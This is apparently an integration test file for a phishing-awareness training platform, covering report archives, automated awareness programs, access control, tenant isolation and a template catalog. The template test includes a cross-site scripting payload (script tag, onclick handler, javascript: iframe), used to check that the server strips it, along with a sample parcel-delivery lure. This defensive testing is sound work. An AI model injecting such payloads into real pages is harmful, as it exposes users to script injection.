  const deniedPdf = await fetch(`${API_URL}/reports/export.pdf?period=90d`, { headers: { Authorization: `Bearer ${viewOnlySession.accessToken}` } });
  assert(deniedPdf.status === 403, 'ANALYST lacks reports.export by default, so PDF export is denied even though viewing the overview is allowed');

  // --- the PDF itself, for a user who does have reports.export ---
  const pdfRes = await fetch(`${API_URL}/reports/export.pdf?period=90d&status=COMPLETED`, { headers: { Authorization: `Bearer ${orgA.accessToken}` } });
  assert(pdfRes.status === 200, 'OWNER (reports.export by default) can download the PDF');
  assert(pdfRes.headers.get('content-type') === 'application/pdf', 'the PDF export sets the correct content type');
  const pdfBuffer = Buffer.from(await pdfRes.arrayBuffer());
  assert(pdfBuffer.subarray(0, 5).toString() === '%PDF-', 'the response is a genuine PDF file, not an error page or a screenshot');
  assert(pdfBuffer.length > 5000, `the generated PDF has real, multi-page content, not a near-empty stub (got ${pdfBuffer.length} bytes)`);

  // --- cross-org isolation ---
  const { body: orgBOverview } = await api('/reports/overview?period=90d', {}, orgB.accessToken);
  assert(orgBOverview.kpis.campaignCount.value === 0 || !orgBOverview.campaigns.some((c) => c.campaignId === campaign.id), "org B's overview never includes org A's campaign");
  const forgedFilter = await api(`/reports/overview?period=90d&campaignIds=${campaign.id}`, {}, orgB.accessToken);
  assert(forgedFilter.body.hasData === false, "org B forging org A's campaign ID into the campaignIds filter gets an empty result, not org A's data");
}

async function testReportArchive(orgA, orgB) {
  console.log('\nReport archive: monthly/quarterly snapshots, frozen overview, automatic e-mail settings, RBAC, isolation');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const now = new Date();
  const year = now.getUTCFullYear();
  const month = now.getUTCMonth() + 1; // the CURRENT month — still under way, so it cannot be archived (T4)
  // The archive is for FINISHED periods: the rest of this test uses the previous month.
  const lastYear = month === 1 ? year - 1 : year;
  const lastMonth = month === 1 ? 12 : month - 1;

  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `archive-${stamp}@example.com`, firstName: 'Arch', lastName: 'Ive' }) }, A);
  const { body: scenarios } = await api('/scenarios', {}, A);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Archive campaign ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [employee.id] }) }, A);
  await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, A);
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body: pending } = await api(`/reports/overview?period=7d&campaignIds=${campaign.id}`, {}, A);
    if (pending.kpis.sent.value >= 1) break;
    await new Promise((resolve) => setTimeout(resolve, 500));
  }

  assert((await api('/reports/snapshots')).status === 401, 'listing the archive requires authentication');
  assert((await api('/reports/snapshots', {}, A)).body.length === 0, 'a fresh organisation starts with an empty archive');

  // --- validation ---
  assert((await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year, month: 13 }) }, A)).status === 400, 'an out-of-range month is rejected');
  assert((await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'QUARTER', year, quarter: 0 }) }, A)).status === 400, 'an out-of-range quarter is rejected');
  const futureYear = year + 2;
  assert((await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year: futureYear, month: 1 }) }, A)).status === 400, 'a period that has not started yet is refused');

  // --- a period still under way is refused: freezing it would keep partial figures under its name ---
  const current = await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year, month }) }, A);
  assert(current.status === 400 && /pas terminée/.test(current.body?.message ?? ''), `the current month cannot be archived yet (got ${current.status})`);
  const currentQuarter = Math.floor((month - 1) / 3) + 1;
  assert((await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'QUARTER', year, quarter: currentQuarter }) }, A)).status === 400, 'nor the current quarter');

  // --- a finished period (last month) is archived as a genuinely FROZEN snapshot ---
  const created = await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year: lastYear, month: lastMonth }) }, A);
  assert(created.status === 200 || created.status === 201, `a report can be created for a finished period (got ${created.status}, ${JSON.stringify(created.body)})`);
  assert(created.body.name.startsWith('Rapport mensuel - '), 'the name is auto-generated, French, and not user-supplied');
  // T7: a month is the organisation's calendar month (Europe/Paris by default), from local midnight on the 1st to the next 1st.
  const parisWallClock = (iso) => new Intl.DateTimeFormat('en-CA', { timeZone: 'Europe/Paris', year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', hourCycle: 'h23' }).format(new Date(iso));
  const pad = (n) => String(n).padStart(2, '0');
  assert(parisWallClock(created.body.periodFrom) === `${lastYear}-${pad(lastMonth)}-01, 00:00` && parisWallClock(created.body.periodTo) === `${year}-${pad(month)}-01, 00:00`, `it covers exactly last month, in the organisation's time zone (got ${parisWallClock(created.body.periodFrom)} → ${parisWallClock(created.body.periodTo)})`);
  assert(!created.body.overview.campaigns.some((c) => c.campaignId === campaign.id), 'a campaign of the current month is not in last month’s report');
  assert(created.body.emailedAt === null, 'a manually-created report is never auto-emailed — only the scheduler does that');
  const snapshotId = created.body.id;

  assert((await api('/reports/snapshots', {}, A)).body.some((s) => s.id === snapshotId), 'the new report appears in the list');
  const fetched = await api(`/reports/snapshots/${snapshotId}`, {}, A);
  assert(fetched.status === 200 && JSON.stringify(fetched.body.overview.kpis) === JSON.stringify(created.body.overview.kpis), 'reading it back returns the same frozen overview, not a live recomputation');

  // --- duplicate for the same period is refused, not silently duplicated ---
  const duplicate = await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year: lastYear, month: lastMonth }) }, A);
  assert(duplicate.status === 409, `a second report for the same period is a conflict, not a silent duplicate (got ${duplicate.status})`);
  assert((await api('/reports/snapshots', {}, A)).body.length === 1, 'the refused duplicate did not get stored');

  // --- the PDF is generated from the FROZEN overview, not a fresh query ---
  const pdfRes = await fetch(`${API_URL}/reports/snapshots/${snapshotId}/export.pdf`, { headers: { Authorization: `Bearer ${A}` } });
  assert(pdfRes.status === 200 && pdfRes.headers.get('content-type') === 'application/pdf', 'the archived report can be downloaded as a PDF');
  const pdfBuffer = Buffer.from(await pdfRes.arrayBuffer());
  assert(pdfBuffer.subarray(0, 5).toString() === '%PDF-' && pdfBuffer.length > 5000, 'a genuine, multi-page PDF, not a stub');

  // --- RBAC: reports.view can read, only reports.export can create/export/delete ---
  const { body: viewer } = await createMember({ firstName: 'Arch', lastName: 'Viewer', email: `archive-viewer-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST' }, A);
  void viewer;
  const viewerSession = await login(`archive-viewer-${stamp}@example.com`, 'Password123!');
  assert((await api('/reports/snapshots', {}, viewerSession.accessToken)).status === 200, 'reports.view (ANALYST default) can list the archive');
  assert((await api(`/reports/snapshots/${snapshotId}`, {}, viewerSession.accessToken)).status === 200, 'and read one');
  assert((await api('/reports/snapshots', { method: 'POST', body: JSON.stringify({ periodType: 'MONTH', year: lastYear, month: lastMonth }) }, viewerSession.accessToken)).status === 403, 'but cannot create one (needs reports.export)');
  assert((await fetch(`${API_URL}/reports/snapshots/${snapshotId}/export.pdf`, { headers: { Authorization: `Bearer ${viewerSession.accessToken}` } })).status === 403, 'nor export the PDF');
  assert((await api(`/reports/snapshots/${snapshotId}`, { method: 'DELETE' }, viewerSession.accessToken)).status === 403, 'nor delete it');

  // --- tenant isolation ---
  assert((await api('/reports/snapshots', {}, B)).body.length === 0, "org B's archive never contains org A's reports");
  assert((await api(`/reports/snapshots/${snapshotId}`, {}, B)).status === 404, "org B cannot read org A's report by id");
  assert((await fetch(`${API_URL}/reports/snapshots/${snapshotId}/export.pdf`, { headers: { Authorization: `Bearer ${B}` } })).status === 404, 'nor export it');
  assert((await api(`/reports/snapshots/${snapshotId}`, { method: 'DELETE' }, B)).status === 404, 'nor delete it');
  assert((await api('/reports/snapshots', {}, A)).body.length === 1, "org B's forged delete attempt left org A's report untouched");

  // --- automatic e-mail settings ---
  assert((await api('/settings/reports')).status === 401, 'reading the schedule settings requires authentication');
  const defaults = await api('/settings/reports', {}, A);
  assert(defaults.body.enabled === false && defaults.body.frequency === 'MONTHLY' && defaults.body.recipients.length === 0, 'automatic e-mailing starts disabled, nobody configured');

  const updated = await api('/settings/reports', { method: 'PUT', body: JSON.stringify({ enabled: true, frequency: 'QUARTERLY', recipients: ['ok@example.com', 'not-an-email', 'OK@Example.com'] }) }, A);
  assert(updated.status === 200 && updated.body.enabled === true && updated.body.frequency === 'QUARTERLY', 'a member allowed to manage settings can turn on automatic e-mailing');
  assert(updated.body.recipients.length === 1 && updated.body.recipients[0] === 'ok@example.com', 'invalid addresses are dropped and duplicates (case-insensitive) collapse, without failing the whole update');

  assert((await api('/settings/reports', {}, viewerSession.accessToken)).status === 403, 'an ANALYST cannot even read the automatic-e-mail settings (organization.settings.manage only)');
  assert((await api('/settings/reports', { method: 'PUT', body: JSON.stringify({ enabled: true }) }, viewerSession.accessToken)).status === 403, 'nor change them');

  assert((await api('/settings/reports', {}, B)).body.enabled === false, "org B's own settings are unaffected by org A turning automatic e-mailing on");

  // --- cleanup: leave org A's schedule back at its default and remove the test report ---
  await api('/settings/reports', { method: 'PUT', body: JSON.stringify({ enabled: false, frequency: 'MONTHLY', recipients: [] }) }, A);
  const del = await api(`/reports/snapshots/${snapshotId}`, { method: 'DELETE' }, A);
  assert(del.status === 200, 'the report owner can delete their own report');
  assert((await api('/reports/snapshots', {}, A)).body.length === 0, 'and it is gone from the archive');
}

async function testAwarenessPrograms(orgA, orgB) {
  console.log('\nAwareness programs: create, schedule, run, idempotence, RBAC, tenant isolation');
  const stamp = Date.now();

  const { body: employee1 } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `program1-${stamp}@example.com`, firstName: 'Program', lastName: 'One' }) }, orgA.accessToken);
  const { body: employee2 } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `program2-${stamp}@example.com`, firstName: 'Program', lastName: 'Two' }) }, orgA.accessToken);
  void employee2;

  const tomorrow = new Date(Date.now() + 24 * 60 * 60 * 1000).toISOString();

  // --- creation, tenant isolation, RBAC on read/write ---
  const { status: createStatus, body: program } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Cyber Awareness ${stamp}`, objective: 'REDUCE_CLICKS', frequency: 'WEEKLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'AFTER_INTERACTION', mode: 'AUTOMATIC', acknowledgedAutomation: true }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'OWNER can create an awareness program');
  assert(program.status === 'DRAFT', 'a newly created program starts in DRAFT');

  const { status: crossReadStatus } = await api(`/awareness-programs/${program.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's program by ID (got 404, not the record)");
  const { body: orgBList } = await api('/awareness-programs', {}, orgB.accessToken);
  assert(!orgBList.some((p) => p.id === program.id), "org A's program never appears in org B's program list");

  const { body: analystUser } = await createMember({ firstName: 'Prog', lastName: 'Analyst', email: `prog-analyst-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  void analystUser;
  const analystSession = await login(`prog-analyst-${stamp}@example.com`, 'Password123!');
  assert((await api(`/awareness-programs/${program.id}`, {}, analystSession.accessToken)).status === 200, 'ANALYST has programs.view by default and can read the program');
  const { status: analystCreateStatus } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: 'Blocked', objective: 'REDUCE_CLICKS', frequency: 'WEEKLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE' }) }, analystSession.accessToken);
  assert(analystCreateStatus === 403, 'ANALYST cannot create an awareness program');

  // --- activation computes next_run_at from the chosen start date ---
  const { body: activated } = await api(`/awareness-programs/${program.id}/activate`, { method: 'POST' }, orgA.accessToken);
  assert(activated.status === 'ACTIVE', 'activating a DRAFT program sets it to ACTIVE');
  assert(Math.abs(new Date(activated.nextRunAt).getTime() - new Date(tomorrow).getTime()) < 1000, "next_run_at equals the chosen future start date on first activation");

  // --- automatic run-now: decision engine picks EASY on an empty history, creates and launches a real campaign ---
  const { status: runNowStatus, body: firstRun } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(runNowStatus === 201 || runNowStatus === 200, 'run-now triggers an immediate execution');
  assert(firstRun.status === 'COMPLETED', 'an AUTOMATIC run completes synchronously (creates + launches the campaign)');
  assert(Boolean(firstRun.campaignId), 'a completed AUTOMATIC run is linked to the campaign it generated');
  assert(firstRun.decisionContext?.difficulty === 'EASY' && firstRun.decisionContext?.reasonCode === 'INITIAL_CALIBRATION', 'the first-ever run picks EASY difficulty with an explainable "initial calibration" reason');
  assert(firstRun.targetCount >= 1, 'the run records how many employees were actually targeted');

  const { body: generatedCampaign } = await api(`/campaigns/${firstRun.campaignId}`, {}, orgA.accessToken);
  assert(generatedCampaign.name.includes(program.name), "the generated campaign's name traces back to the program that created it");

  // --- idempotence: a second run-now while the first campaign is still in flight is refused, not duplicated ---
  const { status: duplicateRunStatus } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(duplicateRunStatus === 409, 'a second run-now while the previous campaign is still in flight is rejected (idempotence guard), not silently duplicated');

  // --- pause / resume recompute the schedule correctly ---
  const { body: paused } = await api(`/awareness-programs/${program.id}/pause`, { method: 'POST' }, orgA.accessToken);
  assert(paused.status === 'PAUSED' && paused.nextRunAt === null, 'pausing an active program clears next_run_at so the scheduler leaves it alone');
  const { body: resumed } = await api(`/awareness-programs/${program.id}/resume`, { method: 'POST' }, orgA.accessToken);
  assert(resumed.status === 'ACTIVE' && resumed.nextRunAt !== null && new Date(resumed.nextRunAt).getTime() > Date.now(), 'resuming a paused program recomputes a fresh, future next_run_at');

  // --- programs.automate is withheld from ADMIN by default (OWNER-only lever) ---
  const { body: adminUser } = await createMember({ firstName: 'Prog', lastName: 'Admin', email: `prog-admin-${stamp}@example.com`, password: 'Password123!', role: 'ADMIN', permissionRevokes: [] }, orgA.accessToken);
  void adminUser;
  const adminSession = await login(`prog-admin-${stamp}@example.com`, 'Password123!');
  const { status: adminModeStatus } = await api(`/awareness-programs/${program.id}/mode`, { method: 'POST', body: JSON.stringify({ mode: 'AUTOMATIC', acknowledgedAutomation: true }) }, adminSession.accessToken);
  assert(adminModeStatus === 403, 'an ADMIN cannot toggle automatic mode by default — programs.automate is OWNER-only');
  const { status: ownerModeStatus } = await api(`/awareness-programs/${program.id}/mode`, { method: 'POST', body: JSON.stringify({ mode: 'MANUAL_APPROVAL', acknowledgedAutomation: true }) }, orgA.accessToken);
  assert(ownerModeStatus === 200 || ownerModeStatus === 201, 'an OWNER can toggle automatic mode');

  // --- MANUAL_APPROVAL: a run proposes a campaign but never sends it until approved ---
  const { body: manualProgram } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Manual Approval ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE', mode: 'MANUAL_APPROVAL' }) },
    orgA.accessToken,
  );
  await api(`/awareness-programs/${manualProgram.id}/activate`, { method: 'POST' }, orgA.accessToken);
  const { body: plannedRun } = await api(`/awareness-programs/${manualProgram.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(plannedRun.status === 'PLANNED', 'a MANUAL_APPROVAL run stops at PLANNED — a proposal, not a sent campaign');
  assert(!plannedRun.campaignId, 'a PLANNED run has not created any campaign yet');

  const { status: secondProposalStatus } = await api(`/awareness-programs/${manualProgram.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(secondProposalStatus === 409, 'a second run-now while a proposal is still pending approval is rejected, not piled on top');

  const { body: approvedRun } = await api(`/awareness-programs/${manualProgram.id}/runs/${plannedRun.id}/approve`, { method: 'POST' }, orgA.accessToken);
  assert(approvedRun.status === 'COMPLETED' && Boolean(approvedRun.campaignId), 'approving a PLANNED run creates and launches the campaign it proposed');

  // --- dismissing a proposal cancels it without ever creating a campaign ---
  const { body: manualProgram2 } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Manual Approval Dismiss ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE', mode: 'MANUAL_APPROVAL' }) },
    orgA.accessToken,
  );
  await api(`/awareness-programs/${manualProgram2.id}/activate`, { method: 'POST' }, orgA.accessToken);
  const { body: dismissableRun } = await api(`/awareness-programs/${manualProgram2.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  const { status: dismissStatus, body: dismissed } = await api(`/awareness-programs/${manualProgram2.id}/runs/${dismissableRun.id}/dismiss`, { method: 'POST' }, orgA.accessToken);
  assert((dismissStatus === 200 || dismissStatus === 201) && dismissed.cancelled === true, 'dismissing a proposal cancels it');
  const { body: dismissedProgram } = await api(`/awareness-programs/${manualProgram2.id}`, {}, orgA.accessToken);
  assert(dismissedProgram.hasCampaignInFlight === false, 'a dismissed proposal never generated a campaign');

  // --- a GROUP-scoped audience only counts that group's members ---
  const { body: group } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Program Group ${stamp}` }) }, orgA.accessToken);
  await api(`/employees/${employee1.id}`, { method: 'PATCH', body: JSON.stringify({ groupIds: [group.id] }) }, orgA.accessToken);
  const { body: groupProgram } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Group Program ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'GROUP', groupId: group.id, trainingStrategy: 'NONE' }) },
    orgA.accessToken,
  );
  assert(groupProgram.audienceCount === 1, "a GROUP-scoped program's audience count reflects only that group's members");

  // --- archiving stops the program for good ---
  const { status: archiveStatus, body: archived } = await api(`/awareness-programs/${program.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert((archiveStatus === 200 || archiveStatus === 201) && archived.archived === true, 'archiving a program succeeds');
  const { body: archivedProgram } = await api(`/awareness-programs/${program.id}`, {}, orgA.accessToken);
  assert(archivedProgram.status === 'ARCHIVED' && archivedProgram.nextRunAt === null, 'an archived program is stopped for good — no next_run_at, the scheduler will never pick it up again');

  // --- pause-all: the organisation-wide kill switch pauses every ACTIVE program in one call,
  // touches nothing outside the caller's tenant, and is withheld from a caller without
  // programs.activate ---
  const { body: killA1 } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Kill Switch A1 ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE' }) },
    orgA.accessToken,
  );
  const { body: killA2 } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Kill Switch A2 ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE' }) },
    orgA.accessToken,
  );
  await api(`/awareness-programs/${killA1.id}/activate`, { method: 'POST' }, orgA.accessToken);
  await api(`/awareness-programs/${killA2.id}/activate`, { method: 'POST' }, orgA.accessToken);
  // Org A already has other ACTIVE programs at this point (manualProgram, manualProgram2 — a
  // MANUAL_APPROVAL program stays ACTIVE regardless of whether its proposals get approved or
  // dismissed, only the run itself changes state) — the kill switch must catch those too, so the
  // expected count is read live rather than hard-coded to "the two just created here".
  const { body: orgAProgramsBeforeKill } = await api('/awareness-programs', {}, orgA.accessToken);
  const expectedPausedCount = orgAProgramsBeforeKill.filter((p) => p.status === 'ACTIVE').length;
  assert(expectedPausedCount >= 4, 'org A has at least four ACTIVE programs going into the kill-switch test (killA1/A2 + the still-active manual-approval ones from earlier in this run)');
  // An automation that would reach nobody cannot be activated (program reliability): org B needs someone in its audience.
  await api('/employees', { method: 'POST', body: JSON.stringify({ email: `killb-${stamp}@example.com`, firstName: 'Kill', lastName: 'B' }) }, orgB.accessToken);
  const { body: killB } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Kill Switch B ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE' }) },
    orgB.accessToken,
  );
  await api(`/awareness-programs/${killB.id}/activate`, { method: 'POST' }, orgB.accessToken);

  const { status: analystPauseAllStatus } = await api('/awareness-programs/pause-all', { method: 'POST' }, analystSession.accessToken);
  assert(analystPauseAllStatus === 403, 'ANALYST cannot trigger the organisation-wide kill switch (no programs.activate)');

  const { status: pauseAllStatus, body: pauseAllResult } = await api('/awareness-programs/pause-all', { method: 'POST' }, orgA.accessToken);
  assert((pauseAllStatus === 200 || pauseAllStatus === 201) && pauseAllResult.pausedCount === expectedPausedCount, `pause-all pauses exactly every ACTIVE program in org A (${expectedPausedCount}), not more, not fewer`);

  const { body: killA1After } = await api(`/awareness-programs/${killA1.id}`, {}, orgA.accessToken);
  const { body: killA2After } = await api(`/awareness-programs/${killA2.id}`, {}, orgA.accessToken);
  assert(killA1After.status === 'PAUSED' && killA1After.nextRunAt === null, 'kill switch actually paused program A1');
  assert(killA2After.status === 'PAUSED' && killA2After.nextRunAt === null, 'kill switch actually paused program A2');

  const { body: killBAfter } = await api(`/awareness-programs/${killB.id}`, {}, orgB.accessToken);
  assert(killBAfter.status === 'ACTIVE', "org A's kill switch never touches org B's still-active program");

  const { status: secondPauseAllStatus, body: secondPauseAllResult } = await api('/awareness-programs/pause-all', { method: 'POST' }, orgA.accessToken);
  assert((secondPauseAllStatus === 200 || secondPauseAllStatus === 201) && secondPauseAllResult.pausedCount === 0, 'calling pause-all again with nothing left active is a no-op, not an error');

  // --- pause-all also sets a durable, organisation-wide lock (distinct from the one-time sweep
  // above): visible via automation-status, attributed to whoever triggered it, scoped to the caller's
  // tenant, and lifted only by an explicit resume-all — never by reactivating an individual program ---
  const { body: automationStatusA } = await api('/awareness-programs/automation-status', {}, orgA.accessToken);
  assert(automationStatusA.paused === true && automationStatusA.pausedBy?.email === orgA.user.email, 'automation-status reflects the durable lock, attributed to the person who triggered it');

  const { body: automationStatusB } = await api('/awareness-programs/automation-status', {}, orgB.accessToken);
  assert(automationStatusB.paused === false, "org A's durable automation lock never affects org B");

  const { status: analystStatusReadStatus, body: analystStatusRead } = await api('/awareness-programs/automation-status', {}, analystSession.accessToken);
  assert((analystStatusReadStatus === 200) && analystStatusRead.paused === true, 'reading automation-status only needs programs.view — ANALYST can see the lock even though only programs.activate can flip it');

  const { status: analystResumeStatus } = await api('/awareness-programs/resume-all', { method: 'POST' }, analystSession.accessToken);
  assert(analystResumeStatus === 403, 'ANALYST cannot lift the organisation-wide kill switch either (no programs.activate)');

  const { status: resumeAllStatus } = await api('/awareness-programs/resume-all', { method: 'POST' }, orgA.accessToken);
  assert(resumeAllStatus === 200 || resumeAllStatus === 201, 'an OWNER can lift the organisation-wide lock');

  const { body: automationStatusAfterResume } = await api('/awareness-programs/automation-status', {}, orgA.accessToken);
  assert(automationStatusAfterResume.paused === false, 'automation-status reflects the lock being lifted');

  const { body: killA1AfterResume } = await api(`/awareness-programs/${killA1.id}`, {}, orgA.accessToken);
  assert(killA1AfterResume.status === 'PAUSED', 'resume-all lifts the organisation-wide lock but never reactivates an individually paused program — that stays a deliberate, separate decision');

  // --- a run whose decision recommends a retest schedules the NEXT cycle on a short, fixed
  // follow-up delay instead of waiting out the program's regular cadence ---
  const { body: retestProgram } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Retest Cycle ${stamp}`, objective: 'REDUCE_CLICKS', frequency: 'QUARTERLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE', mode: 'MANUAL_APPROVAL' }) },
    orgA.accessToken,
  );
  await api(`/awareness-programs/${retestProgram.id}/activate`, { method: 'POST' }, orgA.accessToken);
  const { body: firstRetestRun } = await api(`/awareness-programs/${retestProgram.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(firstRetestRun.decisionContext?.reasonCode === 'INITIAL_CALIBRATION', 'the retest-cycle program also starts on an unremarkable first run');
  const { body: retestProgramAfterFirstRun } = await api(`/awareness-programs/${retestProgram.id}`, {}, orgA.accessToken);
  // A manual launch leaves the program's calendar alone: the next slot stays where activation put it (tomorrow), it is neither moved a whole cadence away nor pulled to the short retest delay.
  const slotShiftHours = Math.abs(new Date(retestProgramAfterFirstRun.nextRunAt).getTime() - new Date(tomorrow).getTime()) / 3_600_000;
  assert(slotShiftHours < 1, 'an unremarkable manual launch leaves the QUARTERLY program\'s calendar where activation put it, not moved to the short retest delay');
}

async function testTemplateCatalog(orgA, orgB) {
  console.log('\nTemplate catalog: platform CMS, versioning, immutability, RGPD-safe XSS sanitization, tenant isolation');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();

  // --- platform-admin surface is off-limits to a regular tenant, any role ---
  const { status: tenantAdminBlocked } = await api('/admin/scenarios', {}, orgA.accessToken);
  assert(tenantAdminBlocked === 403, 'a tenant OWNER cannot list the admin template catalog — platform admin is a separate axis from tenant RBAC');
  const { status: tenantCreateBlocked } = await api('/admin/scenarios', { method: 'POST', body: JSON.stringify({ name: 'x', category: 'IT', subject: 'x', senderName: 'x', senderEmail: 'x@x.com', bodyHtml: 'x' }) }, orgA.accessToken);
  assert(tenantCreateBlocked === 403, 'a tenant OWNER cannot create a global template either');

  // --- create (DRAFT) with an XSS payload — must be sanitized server-side, not just displayed safely ---
  const { status: createStatus, body: created } = await api(
    '/admin/scenarios',
    {
      method: 'POST',
      body: JSON.stringify({
        name: `Livraison ${stamp}`,
        category: 'LIVRAISON',
        difficulty: 'EASY',
        objective: 'IDENTIFY_SUSPICIOUS_LINK',
        tags: ['delivery', 'urgent'],
        subject: 'Votre colis est bloqué',
        senderName: 'Service Livraison',
        senderEmail: 'no-reply@livraison.example',
        bodyHtml: '<p onclick="steal()">Cliquez<script>alert(1)</script></p><iframe src="javascript:alert(2)"></iframe>',
        redFlags: ['URL suspecte'],
      }),
    },
    platformAdmin.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'platform admin can create a global template');
  assert(created.status === 'DRAFT', 'a newly created template starts as DRAFT, not immediately visible');
  assert(!created.bodyHtml.includes('<script') && !created.bodyHtml.includes('onclick') && !created.bodyHtml.includes('<iframe'), 'server-side sanitization strips <script>, event handlers and <iframe> from template HTML, not just the client render path');
  const templateId = created.id;
  const v1Id = created.draftVersionId;

  // --- draft is invisible to tenants until published ---
  const { body: catalogBeforePublish } = await api('/scenarios', {}, orgA.accessToken);
  assert(!catalogBeforePublish.some((s) => s.id === templateId), "a DRAFT template never appears in a tenant's catalog");

  const { status: publishStatus, body: published } = await api(`/admin/scenarios/${templateId}/publish`, { method: 'POST' }, platformAdmin.accessToken);
  assert((publishStatus === 200 || publishStatus === 201) && published.status === 'PUBLISHED' && published.publishedVersionId === v1Id, 'publishing sets the template PUBLISHED and locks in the draft as its published version');

  const { body: catalogAfterPublish } = await api('/scenarios', {}, orgA.accessToken);
  assert(catalogAfterPublish.some((s) => s.id === templateId), 'a PUBLISHED template appears in every tenant catalog');

  // --- a published version is immutable: editing it directly is refused ---
  const { status: directEditBlocked } = await api(`/admin/scenarios/${templateId}/versions/${v1Id}`, { method: 'PATCH', body: JSON.stringify({ subject: 'tampered' }) }, platformAdmin.accessToken);
  assert(directEditBlocked === 409, 'a PUBLISHED version cannot be edited directly — only a new version can supersede it');

  // --- a campaign snapshots the currently-published version at creation time ---
  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `catalog-${stamp}@example.com`, firstName: 'Catalog', lastName: 'Test' }) }, orgA.accessToken);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Catalog immutability ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: templateId, employeeIds: [employee.id] }) }, orgA.accessToken);
  assert(campaign.scenarioId === templateId && campaign.scenarioVersionId === v1Id, 'a new campaign snapshots scenarioVersionId at creation time, not just scenarioId');

  // --- publish a v2 with different content, then verify the existing campaign's report still shows v1 ---
  const { body: v2 } = await api(`/admin/scenarios/${templateId}/versions`, { method: 'POST' }, platformAdmin.accessToken);
  assert(v2.versionNumber === 2 && v2.status === 'DRAFT', 'creating a new version seeds v2 as DRAFT from the currently published content');
  await api(`/admin/scenarios/${templateId}/versions/${v2.id}`, { method: 'PATCH', body: JSON.stringify({ subject: 'CHANGED SUBJECT V2' }) }, platformAdmin.accessToken);
  const { body: republished } = await api(`/admin/scenarios/${templateId}/publish`, { method: 'POST' }, platformAdmin.accessToken);
  assert(republished.publishedVersionId === v2.id, 'publishing v2 makes it the new published version');

  const { body: report } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
  assert(report.campaign.scenario?.name === created.name, "a campaign created before v2 was published still reports the scenario's name as it was at creation time — history never silently changes");

  // --- unpublishing hides it from new use without breaking the existing campaign ---
  const { status: unpublishStatus, body: unpublished } = await api(`/admin/scenarios/${templateId}/unpublish`, { method: 'POST' }, platformAdmin.accessToken);
  assert((unpublishStatus === 200 || unpublishStatus === 201) && unpublished.status === 'UNPUBLISHED', 'unpublishing sets the template UNPUBLISHED');
  const { body: catalogAfterUnpublish } = await api('/scenarios', {}, orgA.accessToken);
  assert(!catalogAfterUnpublish.some((s) => s.id === templateId), 'an UNPUBLISHED template disappears from the tenant catalog immediately (cache invalidated)');
